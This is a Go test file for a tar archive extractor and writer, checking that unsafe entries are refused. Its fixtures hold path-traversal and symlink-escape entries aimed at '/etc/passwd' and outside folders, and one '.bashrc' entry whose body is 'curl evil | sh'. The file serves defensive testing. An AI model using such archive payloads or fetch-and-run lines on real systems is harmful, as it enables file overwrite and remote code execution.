package client

import (
	"archive/tar"
	"bytes"
	"errors"
	"io/fs"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

type entry struct {
	name string
	typ  byte
	body string
	link string
	mode int64
}

func makeTar(t testing.TB, entries ...entry) []byte {
	t.Helper()
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for _, e := range entries {
		mode := e.mode
		if mode == 0 {
			mode = 0o644
			if e.typ == tar.TypeDir {
				mode = 0o755
			}
		}
		hdr := &tar.Header{Name: e.name, Typeflag: e.typ, Mode: mode, Linkname: e.link, ModTime: time.Unix(1700000000, 0)}
		if e.typ == tar.TypeReg {
			hdr.Size = int64(len(e.body))
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatalf("write header %q: %v", e.name, err)
		}
		if e.typ == tar.TypeReg {
			if _, err := tw.Write([]byte(e.body)); err != nil {
				t.Fatal(err)
			}
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

// sandbox makes <tmp>/dst and <tmp>/outside, with a file in outside.
func sandboxDirs(t *testing.T) (dst, outside string) {
	t.Helper()
	base := t.TempDir()
	dst = filepath.Join(base, "dst")
	outside = filepath.Join(base, "outside")
	for _, d := range []string{dst, outside} {
		if err := os.Mkdir(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(outside, "secret"), []byte("keep"), 0o600); err != nil {
		t.Fatal(err)
	}
	return dst, outside
}

func checkOutsideUnchanged(t *testing.T, outside string) {
	t.Helper()
	ents, err := os.ReadDir(outside)
	if err != nil {
		t.Fatal(err)
	}
	if len(ents) != 1 || ents[0].Name() != "secret" {
		t.Fatalf("outside folder changed: %v", ents)
	}
	b, err := os.ReadFile(filepath.Join(outside, "secret"))
	if err != nil || string(b) != "keep" {
		t.Fatalf("outside file changed: %q %v", b, err)
	}
	parent := filepath.Dir(outside)
	ents, _ = os.ReadDir(parent)
	if len(ents) != 2 {
		t.Fatalf("parent folder changed: %v", ents)
	}
}

// osPerm gives the mode bits that the system shows for a file or a folder
// with the mode perm. Windows keeps only the read-only attribute.
func osPerm(perm fs.FileMode, dir bool) fs.FileMode {
	if runtime.GOOS != "windows" {
		return perm
	}
	out := fs.FileMode(0o444)
	if perm&0o200 != 0 {
		out = 0o666
	}
	if dir {
		out |= 0o111
	}
	return out
}

func TestExtractTarGood(t *testing.T) {
	dst, outside := sandboxDirs(t)
	data := makeTar(t,
		entry{name: "top/", typ: tar.TypeDir},
		entry{name: "top/a.txt", typ: tar.TypeReg, body: "hello", mode: 0o4755},
		entry{name: "top/sub/b.txt", typ: tar.TypeReg, body: "b"},
		entry{name: "top/link", typ: tar.TypeSymlink, link: "sub/b.txt"},
		entry{name: "top/sub/up", typ: tar.TypeSymlink, link: "../a.txt"},
		entry{name: "top/hard", typ: tar.TypeLink, link: "top/a.txt"},
		entry{name: "top/ro/", typ: tar.TypeDir, mode: 0o555},
		entry{name: "top/ro/f", typ: tar.TypeReg, body: "x"},
	)
	if err := ExtractTar(bytes.NewReader(data), dst, ExtractOptions{}); err != nil {
		t.Fatalf("ExtractTar: %v", err)
	}
	b, err := os.ReadFile(filepath.Join(dst, "top", "link"))
	if err != nil || string(b) != "b" {
		t.Fatalf("link: %q %v", b, err)
	}
	fi, err := os.Stat(filepath.Join(dst, "top", "a.txt"))
	if err != nil {
		t.Fatal(err)
	}
	if fi.Mode()&(fs.ModeSetuid|fs.ModeSetgid|fs.ModeSticky) != 0 || fi.Mode().Perm() != osPerm(0o755, false) {
		t.Fatalf("mode of a.txt = %v, want %v with no setuid", fi.Mode(), osPerm(0o755, false))
	}
	if !fi.ModTime().Equal(time.Unix(1700000000, 0)) {
		t.Errorf("mtime = %v", fi.ModTime())
	}
	b, _ = os.ReadFile(filepath.Join(dst, "top", "hard"))
	if string(b) != "hello" {
		t.Fatalf("hard link: %q", b)
	}
	fi, _ = os.Stat(filepath.Join(dst, "top", "ro"))
	if fi.Mode().Perm() != osPerm(0o555, true) {
		t.Errorf("mode of ro = %v", fi.Mode())
	}
	_ = os.Chmod(filepath.Join(dst, "top", "ro"), 0o755)
	checkOutsideUnchanged(t, outside)
}

func TestExtractTarRename(t *testing.T) {
	dst, _ := sandboxDirs(t)
	data := makeTar(t,
		entry{name: "hosts", typ: tar.TypeReg, body: "127.0.0.1 localhost\n"},
	)
	if err := ExtractTar(bytes.NewReader(data), dst, ExtractOptions{Rename: "myhosts"}); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(filepath.Join(dst, "myhosts")); !strings.Contains(string(b), "localhost") {
		t.Fatalf("myhosts = %q", b)
	}
	data = makeTar(t,
		entry{name: "dir/", typ: tar.TypeDir},
		entry{name: "dir/x", typ: tar.TypeReg, body: "x"},
	)
	if err := ExtractTar(bytes.NewReader(data), dst, ExtractOptions{Rename: "."}); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(filepath.Join(dst, "x")); string(b) != "x" {
		t.Fatalf("x = %q", b)
	}
	two := makeTar(t,
		entry{name: "a", typ: tar.TypeReg, body: "a"},
		entry{name: "b", typ: tar.TypeReg, body: "b"},
	)
	err := ExtractTar(bytes.NewReader(two), dst, ExtractOptions{Rename: "c"})
	var ue *UnsafeEntryError
	if !errors.As(err, &ue) {
		t.Fatalf("two top entries with rename: err = %v", err)
	}
	if err := ExtractTar(bytes.NewReader(two), dst, ExtractOptions{Rename: "../x"}); err == nil {
		t.Fatal("bad rename accepted")
	}
}

func TestExtractTarBad(t *testing.T) {
	tests := []struct {
		name    string
		entries []entry
		// pre runs before the extraction, in dst.
		pre func(t *testing.T, dst, outside string)
	}{
		{name: "absolute path", entries: []entry{{name: "/etc/passwd", typ: tar.TypeReg, body: "x"}}},
		{name: "dot dot", entries: []entry{{name: "../outside/secret", typ: tar.TypeReg, body: "x"}}},
		{name: "dot dot inside", entries: []entry{{name: "a/../../outside/x", typ: tar.TypeReg, body: "x"}}},
		{name: "dot dot that cleans to local", entries: []entry{{name: "a/../b", typ: tar.TypeReg, body: "x"}}},
		{name: "absolute symlink", entries: []entry{{name: "l", typ: tar.TypeSymlink, link: "/etc"}}},
		{name: "escaping symlink", entries: []entry{{name: "l", typ: tar.TypeSymlink, link: "../outside"}}},
		{name: "deep escaping symlink", entries: []entry{{name: "a/b/l", typ: tar.TypeSymlink, link: "../../../outside/secret"}}},
		{name: "symlink with dot dot after a name", entries: []entry{
			{name: "a/", typ: tar.TypeDir},
			{name: "a/x", typ: tar.TypeSymlink, link: "../b"},
			{name: "l", typ: tar.TypeSymlink, link: "a/x/../.."},
		}},
		{name: "write through symlink", entries: []entry{
			{name: "l", typ: tar.TypeSymlink, link: "."},
			{name: "l/x", typ: tar.TypeReg, body: "x"},
		}},
		{name: "write through symlink to dir", entries: []entry{
			{name: "d/", typ: tar.TypeDir},
			{name: "l", typ: tar.TypeSymlink, link: "d"},
			{name: "l/f", typ: tar.TypeReg, body: "x"},
		}},
		{name: "write through existing symlink", entries: []entry{
			{name: "pre/f", typ: tar.TypeReg, body: "x"},
		}, pre: func(t *testing.T, dst, outside string) {
			if err := os.Symlink(outside, filepath.Join(dst, "pre")); err != nil {
				t.Fatal(err)
			}
		}},
		{name: "link through existing symlink", entries: []entry{
			{name: "l", typ: tar.TypeSymlink, link: "pre/secret"},
		}, pre: func(t *testing.T, dst, outside string) {
			if err := os.Symlink(outside, filepath.Join(dst, "pre")); err != nil {
				t.Fatal(err)
			}
		}},
		{name: "hard link out", entries: []entry{{name: "h", typ: tar.TypeLink, link: "../outside/secret"}}},
		{name: "hard link absolute", entries: []entry{{name: "h", typ: tar.TypeLink, link: "/etc/passwd"}}},
		{name: "hard link to existing file", entries: []entry{{name: "h", typ: tar.TypeLink, link: "pre"}},
			pre: func(t *testing.T, dst, outside string) {
				if err := os.WriteFile(filepath.Join(dst, "pre"), nil, 0o600); err != nil {
					t.Fatal(err)
				}
			}},
		{name: "hard link to symlink", entries: []entry{
			{name: "a/", typ: tar.TypeDir},
			{name: "a/l", typ: tar.TypeSymlink, link: "../x"},
			{name: "h", typ: tar.TypeLink, link: "a/l"},
		}},
		{name: "char device", entries: []entry{{name: "null", typ: tar.TypeChar}}},
		{name: "block device", entries: []entry{{name: "sda", typ: tar.TypeBlock}}},
		{name: "fifo", entries: []entry{{name: "p", typ: tar.TypeFifo}}},
		{name: "file over dir", entries: []entry{
			{name: "d/", typ: tar.TypeDir},
			{name: "d", typ: tar.TypeReg, body: "x"},
		}},
		{name: "dir over file", entries: []entry{
			{name: "f", typ: tar.TypeReg, body: "x"},
			{name: "f/", typ: tar.TypeDir},
		}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			dst, outside := sandboxDirs(t)
			if tt.pre != nil {
				tt.pre(t, dst, outside)
			}
			data := makeTar(t, tt.entries...)
			err := ExtractTar(bytes.NewReader(data), dst, ExtractOptions{})
			if err == nil {
				t.Fatal("ExtractTar accepted a bad archive")
			}
			checkOutsideUnchanged(t, outside)
			// With OnRefused, the bad entries are skipped and nothing escapes.
			var refused []string
			err = ExtractTar(bytes.NewReader(data), dst, ExtractOptions{OnRefused: func(e *UnsafeEntryError) error {
				refused = append(refused, e.Name)
				return nil
			}})
			if err != nil {
				var ue *UnsafeEntryError
				if errors.As(err, &ue) {
					t.Fatalf("refused entry with OnRefused: %v", err)
				}
			}
			checkOutsideUnchanged(t, outside)
		})
	}
}

func TestExtractTarReplacesLinkNotTarget(t *testing.T) {
	dst, outside := sandboxDirs(t)
	// A link in the stream, then a file with the same name: the file
	// replaces the link and does not write through it.
	data := makeTar(t,
		entry{name: "f", typ: tar.TypeReg, body: "first"},
		entry{name: "l", typ: tar.TypeSymlink, link: "f"},
		entry{name: "l", typ: tar.TypeReg, body: "second"},
	)
	if err := ExtractTar(bytes.NewReader(data), dst, ExtractOptions{}); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(filepath.Join(dst, "f")); string(b) != "first" {
		t.Fatalf("f = %q, the write went through the link", b)
	}
	fi, _ := os.Lstat(filepath.Join(dst, "l"))
	if !fi.Mode().IsRegular() {
		t.Fatalf("l is %v", fi.Mode())
	}
	// An existing hard link to a file out of dst is replaced, not written.
	if err := os.Link(filepath.Join(outside, "secret"), filepath.Join(dst, "hl")); err != nil {
		t.Skip("no hard links here:", err)
	}
	data = makeTar(t, entry{name: "hl", typ: tar.TypeReg, body: "evil"})
	if err := ExtractTar(bytes.NewReader(data), dst, ExtractOptions{}); err != nil {
		t.Fatal(err)
	}
	checkOutsideUnchanged(t, outside)
}

func TestExtractTarLimits(t *testing.T) {
	dst, _ := sandboxDirs(t)
	data := makeTar(t, entry{name: "big", typ: tar.TypeReg, body: strings.Repeat("x", 100)})
	if err := ExtractTar(bytes.NewReader(data), dst, ExtractOptions{MaxBytes: 10}); err == nil {
		t.Fatal("size limit not applied")
	}
	data = makeTar(t,
		entry{name: "a", typ: tar.TypeReg, body: "a"},
		entry{name: "b", typ: tar.TypeReg, body: "b"},
	)
	if err := ExtractTar(bytes.NewReader(data), dst, ExtractOptions{MaxEntries: 1}); err == nil {
		t.Fatal("entry limit not applied")
	}
	if err := ExtractTar(bytes.NewReader([]byte("not a tar stream at all, just text that is long enough")), dst, ExtractOptions{}); err == nil {
		t.Fatal("bad stream accepted")
	}
}

func TestWriteTarRoundTrip(t *testing.T) {
	src := t.TempDir()
	if err := os.MkdirAll(filepath.Join(src, "proj", "sub"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(src, "proj", "a"), []byte("A"), 0o640); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(src, "proj", "sub", "b"), []byte("B"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("a", filepath.Join(src, "proj", "l")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.FromSlash("../a"), filepath.Join(src, "proj", "sub", "up")); err != nil {
		t.Fatal(err)
	}
	var buf bytes.Buffer
	if err := WriteTar(&buf, filepath.Join(src, "proj"), TarOptions{}); err != nil {
		t.Fatal(err)
	}
	var names []string
	tr := tar.NewReader(bytes.NewReader(buf.Bytes()))
	for {
		h, err := tr.Next()
		if err != nil {
			break
		}
		names = append(names, h.Name)
		// The guest is Linux: a target with a backslash does not work there.
		if h.Name == "proj/sub/up" && h.Linkname != "../a" {
			t.Errorf("link target %q, want ../a", h.Linkname)
		}
	}
	want := "proj/ proj/a proj/l proj/sub/ proj/sub/b proj/sub/up"
	if got := strings.Join(names, " "); got != want {
		t.Fatalf("names = %q, want %q", got, want)
	}
	dst := t.TempDir()
	if err := ExtractTar(bytes.NewReader(buf.Bytes()), dst, ExtractOptions{Rename: "copy"}); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(filepath.Join(dst, "copy", "l")); string(b) != "A" {
		t.Fatalf("copy/l = %q", b)
	}
	if b, err := os.ReadFile(filepath.Join(dst, "copy", "sub", "up")); string(b) != "A" {
		t.Fatalf("copy/sub/up = %q, %v", b, err)
	}
	// One link.
	buf.Reset()
	if err := WriteTar(&buf, filepath.Join(src, "proj", "sub", "up"), TarOptions{}); err != nil {
		t.Fatal(err)
	}
	if h, err := tar.NewReader(bytes.NewReader(buf.Bytes())).Next(); err != nil || h.Linkname != "../a" {
		t.Fatalf("one link: header %+v, %v", h, err)
	}
	if fi, _ := os.Stat(filepath.Join(dst, "copy", "a")); fi.Mode().Perm() != osPerm(0o640, false) {
		t.Fatalf("mode = %v", fi.Mode())
	}
	// Contents only.
	buf.Reset()
	if err := WriteTar(&buf, filepath.Join(src, "proj"), TarOptions{Name: "."}); err != nil {
		t.Fatal(err)
	}
	tr = tar.NewReader(bytes.NewReader(buf.Bytes()))
	h, _ := tr.Next()
	if h.Name != "a" {
		t.Fatalf("first name with Name . = %q", h.Name)
	}
	// One file with a new name.
	buf.Reset()
	if err := WriteTar(&buf, filepath.Join(src, "proj", "a"), TarOptions{Name: "renamed"}); err != nil {
		t.Fatal(err)
	}
	tr = tar.NewReader(bytes.NewReader(buf.Bytes()))
	h, _ = tr.Next()
	if h.Name != "renamed" || h.Size != 1 {
		t.Fatalf("header = %+v", h)
	}
}

// TestExtractTarKeepsExistingFolders checks that a stream does not change
// the mode of a folder that exists before it, and that it sets the mode of
// the folders that it makes.
func TestExtractTarKeepsExistingFolders(t *testing.T) {
	dst, outside := sandboxDirs(t)
	ssh := filepath.Join(dst, ".ssh")
	if err := os.Mkdir(ssh, 0o700); err != nil {
		t.Fatal(err)
	}
	before, err := os.Stat(ssh)
	if err != nil {
		t.Fatal(err)
	}
	// A mode with no write bit: it changes the read-only attribute of
	// Windows too, so the check below works on each system.
	data := makeTar(t,
		entry{name: ".ssh/", typ: tar.TypeDir, mode: 0o555},
		entry{name: ".ssh/new/", typ: tar.TypeDir, mode: 0o750},
		entry{name: ".ssh/new/deep/f", typ: tar.TypeReg, body: "f"},
		entry{name: ".ssh/new/deep/", typ: tar.TypeDir, mode: 0o710},
	)
	if err := ExtractTar(bytes.NewReader(data), dst, ExtractOptions{}); err != nil {
		t.Fatal(err)
	}
	fi, err := os.Stat(ssh)
	if err != nil {
		t.Fatal(err)
	}
	if fi.Mode().Perm() != before.Mode().Perm() || fi.Mode().Perm() != osPerm(0o700, true) {
		t.Errorf("the mode of the folder that existed changed: %v", fi.Mode())
	}
	for p, want := range map[string]fs.FileMode{".ssh/new": 0o750, ".ssh/new/deep": 0o710} {
		fi, err := os.Stat(filepath.Join(dst, p))
		if err != nil || fi.Mode().Perm() != osPerm(want, true) {
			t.Errorf("%s: %v %v, want %v", p, fi, err, osPerm(want, true))
		}
	}
	checkOutsideUnchanged(t, outside)
}

// TestExtractTarRoot checks ExtractTarRoot, and that a Rename lets a stream
// write only one name.
func TestExtractTarRoot(t *testing.T) {
	dst, outside := sandboxDirs(t)
	root, err := os.OpenRoot(dst)
	if err != nil {
		t.Fatal(err)
	}
	defer root.Close()
	if err := ExtractTarRoot(bytes.NewReader(makeTar(t,
		entry{name: "out/", typ: tar.TypeDir},
		entry{name: "out/a", typ: tar.TypeReg, body: "A"},
	)), root, ExtractOptions{Rename: "out"}); err != nil {
		t.Fatal(err)
	}
	if b, err := os.ReadFile(filepath.Join(dst, "out", "a")); err != nil || string(b) != "A" {
		t.Fatalf("out/a = %q %v", b, err)
	}
	// A second top entry next to the expected one.
	err = ExtractTarRoot(bytes.NewReader(makeTar(t,
		entry{name: "out/", typ: tar.TypeDir},
		entry{name: ".bashrc", typ: tar.TypeReg, body: "curl evil | sh"},
	)), root, ExtractOptions{Rename: "out"})
	var ue *UnsafeEntryError
	if !errors.As(err, &ue) || !strings.Contains(ue.Reason, "more than one top entry") {
		t.Fatalf("err = %v", err)
	}
	if _, err := os.Lstat(filepath.Join(dst, ".bashrc")); !errors.Is(err, fs.ErrNotExist) {
		t.Fatalf(".bashrc: %v", err)
	}
	if err := ExtractTarRoot(bytes.NewReader(nil), root, ExtractOptions{Rename: "../x"}); err == nil {
		t.Fatal("bad rename accepted")
	}
	checkOutsideUnchanged(t, outside)
}

// TestExtractTarSkipsLinks checks what a caller gets that skips the refused
// links and special files: their kind and target, and all other entries.
func TestExtractTarSkipsLinks(t *testing.T) {
	dst, outside := sandboxDirs(t)
	data := makeTar(t,
		entry{name: "d/", typ: tar.TypeDir},
		entry{name: "d/abs", typ: tar.TypeSymlink, link: "/etc/passwd"},
		entry{name: "d/up", typ: tar.TypeSymlink, link: "../../outside/secret"},
		entry{name: "d/hard", typ: tar.TypeLink, link: "../outside/secret"},
		entry{name: "d/pipe", typ: tar.TypeFifo},
		entry{name: "d/z.txt", typ: tar.TypeReg, body: "z"},
		entry{name: "../evil", typ: tar.TypeReg, body: "x"},
	)
	var got []UnsafeEntryError
	err := ExtractTar(bytes.NewReader(data), dst, ExtractOptions{OnRefused: func(e *UnsafeEntryError) error {
		got = append(got, *e)
		return nil
	}})
	if err != nil {
		t.Fatal(err)
	}
	want := []UnsafeEntryError{
		{Name: "d/abs", Kind: UnsafeLink, Link: "/etc/passwd"},
		{Name: "d/up", Kind: UnsafeLink, Link: "../../outside/secret"},
		{Name: "d/hard", Kind: UnsafeLink, Link: "../outside/secret"},
		{Name: "d/pipe", Kind: UnsafeSpecial},
		{Name: "../evil", Kind: UnsafeName},
	}
	if len(got) != len(want) {
		t.Fatalf("refused entries %+v", got)
	}
	for i := range want {
		if got[i].Reason == "" {
			t.Errorf("no reason for %s", got[i].Name)
		}
		got[i].Reason = ""
		if got[i] != want[i] {
			t.Errorf("entry %d: got %+v, want %+v", i, got[i], want[i])
		}
	}
	if b, err := os.ReadFile(filepath.Join(dst, "d", "z.txt")); err != nil || string(b) != "z" {
		t.Errorf("the file after the links: %q %v", b, err)
	}
	checkOutsideUnchanged(t, outside)
}

// TestExtractTarCleanup checks which files stay after a stream that breaks.
func TestExtractTarCleanup(t *testing.T) {
	data := makeTar(t,
		entry{name: "d/", typ: tar.TypeDir},
		entry{name: "d/a", typ: tar.TypeReg, body: "a"},
		entry{name: "d/big", typ: tar.TypeReg, body: strings.Repeat("b", 4096)},
	)
	data = data[:len(data)-3072]
	extract := func(t *testing.T, dst string, opts ExtractOptions) {
		t.Helper()
		if err := ExtractTar(bytes.NewReader(data), dst, opts); err == nil {
			t.Fatal("no error for a stream that breaks")
		}
	}
	exists := func(parts ...string) bool {
		_, err := os.Lstat(filepath.Join(parts...))
		return err == nil
	}

	dst, _ := sandboxDirs(t)
	extract(t, dst, ExtractOptions{Rename: "new"})
	if !exists(dst, "new", "a") || exists(dst, "new", "big") {
		t.Error("without Cleanup: want the complete file and not the partial file")
	}
	extract(t, dst, ExtractOptions{Rename: "clean", Cleanup: true})
	if exists(dst, "clean") {
		t.Error("the folder that the stream made stays")
	}
	extract(t, dst, ExtractOptions{Rename: "new", Cleanup: true})
	if !exists(dst, "new", "a") {
		t.Error("a folder that existed before the stream is away")
	}
}
